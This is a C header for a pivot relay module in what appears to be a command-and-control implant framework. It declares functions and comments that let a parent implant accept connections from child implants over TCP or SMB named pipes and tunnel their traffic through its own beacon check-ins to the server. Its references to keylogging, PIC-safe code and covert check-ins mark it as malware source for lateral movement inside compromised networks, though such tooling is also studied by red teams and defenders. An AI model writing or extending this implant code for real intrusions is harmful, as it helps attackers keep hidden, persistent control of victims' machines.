#ifndef IMPLANT_PIVOT_H
#define IMPLANT_PIVOT_H

/*
 * Beacon->beacon pivot relay (wire task 21 "pivot"; see docs/protocol.md
 * "Pivoting"). The parent implant listens on a TCP port; a CHILD implant
 * (a stock tcp-transport payload pointed at that port) connects once per
 * check-in and exchanges ONE complete Halite frame per connection. Each
 * accepted connection is one relay slot:
 *
 *   child frame in  -> queued in the slot -> rides the parent's NEXT
 *                      check-in as a CI_RELAY record (REL_ID + the raw
 *                      frame, header included)
 *   server reply    -> comes back wrapped in RS_RELAY (same REL_ID, the
 *                      child's COMPLETE response frame) -> written to the
 *                      slot's socket verbatim; the slot is freed
 *
 * The beacon loop never blocks on child sockets: a per-connection reader
 * thread does the blocking recv, and pivot_deliver (called from
 * handle_checkin_response) writes the reply with a bounded send timeout.
 * Queued frames survive until the check-in carrying them is ACKNOWLEDGED
 * (pivot_ack_relays, mirroring the pending-results queue's per-record
 * cleanup); a frame whose reply never arrives is reaped by pivot_sweep.
 *
 * Thread safety: the slot table is guarded by a tiny spinlock (the same
 * Interlocked* pattern as keylog.c - no api-table entry, PIC-safe). Only
 * the beacon thread frees QUEUED/ORPHAN slots (deliver/sweep/stop); a
 * reader thread frees its own slot only while it is still CONNECTED and
 * re-checks its rel_id under the lock, so a recycled slot index can never
 * be double-freed.
 */

#include "implant.h"

#define PIVOT_MAX_SLOTS 4          /* concurrent relayed child connections */
#define PIVOT_DEFAULT_BIND "127.0.0.1" /* bind when the task omits one */
/* Per-task TK_FLAGS bits shared with the server’s pivot encoder. */
#define PIVOT_ALLOW_ALL 0x01u
#define PIVOT_SMB       0x02u

/* One queued child frame, as handed to the check-in builder. The pointers
 * are pivot-owned and stable until the next beacon-thread pivot call. */
typedef struct {
    uint64_t        rel_id;
    const uint8_t  *frame; /* the COMPLETE child frame (header included) */
    size_t          len;
} pivot_relay_ref;

/* Starts (or replaces) the pivot listener on *port*, bound to *bind*
 * (NULL/empty -> PIVOT_DEFAULT_BIND). An already-running listener on a
 * DIFFERENT port is replaced (its slots close); the same port is a no-op.
 * Returns 0 (listening), 1 (already listening on this port) or -1 (a
 * required ws2_32 slot is missing, or socket/bind/listen failed). */
int pivot_start(uint32_t port, const char *bind);

/* Starts (or replaces) a local SMB named-pipe listener. Bare names and
 * \\.\pipe\name are accepted; a remote UNC path is reduced to its pipe
 * component because the parent always creates the pipe locally. The same
 * path/ACL is a no-op; a different listener replaces the old one. */
int pivot_start_smb(const char *pipe, int allow_all);

/* Stops the listener and closes every relay slot. Returns 0, or -1 when
 * no listener is running. */
int pivot_stop(void);

/* 1 when a listener is running; *port_out (may be NULL) receives the port
 * it is bound to. */
int pivot_active(uint32_t *port_out);

/* Beacon-loop hooks (main.c) ------------------------------------------ */

/* Copies references to every QUEUED child frame into *out (up to
 * PIVOT_MAX_SLOTS entries) and returns the count. build_checkin_body wraps
 * each into a CI_RELAY record - but only those that fit the exchange's
 * remaining budget (a relay that does not fit stays queued and rides the
 * next check-in). */
size_t pivot_relay_refs(pivot_relay_ref *out);

/* Total relay bytes one check-in may carry on an unlimited transport
 * (the server's 16 MiB raw-TCP body cap bounds the parent's whole frame;
 * see relay_put in main.c). Budgeted transports use the request budget
 * instead. */
#define PIVOT_RELAY_TOTAL_MAX (12u * 1024u * 1024u)

/* Drops the queued frame buffers of exactly the relays the acknowledged
 * check-in CARRIED (*rel_ids lists their relay ids; mirrors
 * clear_pending's per-record cleanup on the results queue). The slots and
 * their sockets stay until pivot_deliver writes the reply or pivot_sweep
 * reaps the orphan. Relays that did not fit keep their frames. */
void pivot_ack_relays(const uint64_t *rel_ids, size_t n);

/* Delivers one child's COMPLETE response frame (the REL_FRAME payload of
 * an RS_RELAY record) to the slot waiting on *rel_id*: writes it to the
 * child's socket and frees the slot. Returns 1 when delivered, 0 when the
 * rel_id is unknown or stale (the parent session is unaffected). */
int pivot_deliver(uint64_t rel_id, const void *frame, size_t len);

/* Reaps slots whose reply never arrived: orphans (acknowledged carrying
 * check-in, no RS_RELAY seen) after a minute, and queued frames stuck
 * behind a failing transport after half an hour. Called once per beacon
 * cycle; never blocks on socket I/O beyond closesocket. */
void pivot_sweep(void);

#endif /* IMPLANT_PIVOT_H */
